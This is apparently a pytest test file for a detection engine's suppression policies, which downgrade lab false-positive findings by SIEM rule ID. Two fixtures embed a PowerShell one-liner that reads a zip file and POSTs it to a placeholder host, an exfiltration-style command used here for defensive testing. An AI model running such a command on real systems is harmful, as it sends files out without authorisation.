"""Data-driven suppression policies (lab false-positive demotion)."""
import pytest
import yaml

from orchestrator.detection_engine import reset_engine
from orchestrator.evidence import assess_evidence
from orchestrator.suppressions import SuppressionError, apply_suppressions, load_suppressions


def _policy(**overrides):
    policy = {
        "id": "SUP-TEST",
        "action": "downgrade_status",
        "status": "observed",
        "when_rule_ids": ["100102"],
        "downgrade_findings": ["account_discovery"],
        "unless_any_kind": ["signed_binary_script_execution"],
    }
    policy.update(overrides)
    return policy


def _finding(kind, status="suspicious", rule_id=None):
    finding = {"kind": kind, "status": status, "detail": kind, "timestamp": "2026-11-13T08:00:00Z",
               "evidence_refs": [{"index": "alerts", "id": "1"}]}
    if rule_id:
        finding["siem_rule_id"] = rule_id
    return finding


def test_policy_downgrades_only_matching_rule_ids():
    findings = [_finding("account_discovery", rule_id="100102"),
                _finding("account_discovery", rule_id="999999")]

    applied = apply_suppressions(findings, [_policy()])

    assert applied == ["SUP-TEST"]
    assert findings[0]["status"] == "observed"
    assert findings[0]["suppression_id"] == "SUP-TEST"
    assert findings[1]["status"] == "suspicious"
    assert "suppression_id" not in findings[1]


def test_policy_skips_when_corroborating_kind_is_strong():
    findings = [_finding("account_discovery", rule_id="100102"),
                _finding("signed_binary_script_execution", rule_id="100200")]

    applied = apply_suppressions(findings, [_policy()])

    assert applied == []
    assert findings[0]["status"] == "suspicious"


def test_corroborating_kind_must_be_strong():
    findings = [_finding("account_discovery", rule_id="100102"),
                _finding("signed_binary_script_execution", status="observed", rule_id="100200")]

    assert apply_suppressions(findings, [_policy()]) == ["SUP-TEST"]


def test_already_observed_findings_are_not_marked():
    findings = [_finding("account_discovery", status="observed", rule_id="100102")]

    assert apply_suppressions(findings, [_policy()]) == []
    assert "suppression_id" not in findings[0]


def test_unknown_action_and_duplicate_ids_are_rejected(tmp_path):
    bad_action = tmp_path / "bad_action.yaml"
    bad_action.write_text(yaml.safe_dump({"suppressions": [_policy(action="drop")]}), encoding="utf-8")
    with pytest.raises(SuppressionError, match="action"):
        load_suppressions(bad_action)

    duplicate = tmp_path / "duplicate.yaml"
    duplicate.write_text(yaml.safe_dump({"suppressions": [_policy(), _policy()]}), encoding="utf-8")
    with pytest.raises(SuppressionError, match="duplicate"):
        load_suppressions(duplicate)


def test_lab_suppression_file_loads():
    policies = load_suppressions()

    assert {policy["id"] for policy in policies} >= {"SUP-LAB-INVENTORY", "SUP-LAB-BACKUP"}


def _event(command, rule_id, level=0):
    return {
        "timestamp": "2026-11-13T08:00:00Z",
        "agent": {"id": "005", "name": "windows01", "ip": "10.0.0.10"},
        "rule": {"id": rule_id, "level": level, "groups": []},
        "data": {"win": {"system": {"eventID": "1"}, "eventdata": {
            "CommandLine": command, "Image": "powershell.exe", "ParentImage": "cmd.exe"}}},
    }


def test_engine_applies_lab_suppression_to_file_transfer(monkeypatch):
    event = _event(
        "powershell.exe -c \"$b=[IO.File]::ReadAllBytes('C:\\\\a.zip'); "
        "$c.UploadFile('https://example.test','POST',$b)\"",
        rule_id="100105",
        level=8,
    )
    monkeypatch.setenv("DETECTION_ENGINE", "1")
    monkeypatch.setenv("DETECTION_PACKS", "core")
    reset_engine()

    assessment = assess_evidence([event])
    finding = next(item for item in assessment["findings"]
                   if item["kind"] == "file_transfer_command")

    assert finding["status"] == "observed"
    assert finding["suppression_id"] == "SUP-LAB-BACKUP"
    assert set(assessment["suppressions_applied"]) == {"SUP-LAB-BACKUP"}
    assert len(assessment["suppressions_applied"]) == 3


def test_engine_does_not_apply_suppression_to_other_rule_ids(monkeypatch):
    event = _event(
        "powershell.exe -c \"$b=[IO.File]::ReadAllBytes('C:\\\\a.zip'); "
        "$c.UploadFile('https://example.test','POST',$b)\"",
        rule_id="999999",
        level=8,
    )
    monkeypatch.setenv("DETECTION_ENGINE", "1")
    monkeypatch.setenv("DETECTION_PACKS", "core")
    reset_engine()

    assessment = assess_evidence([event])
    finding = next(item for item in assessment["findings"]
                   if item["kind"] == "file_transfer_command")

    assert "suppression_id" not in finding
    assert assessment["suppressions_applied"] == []
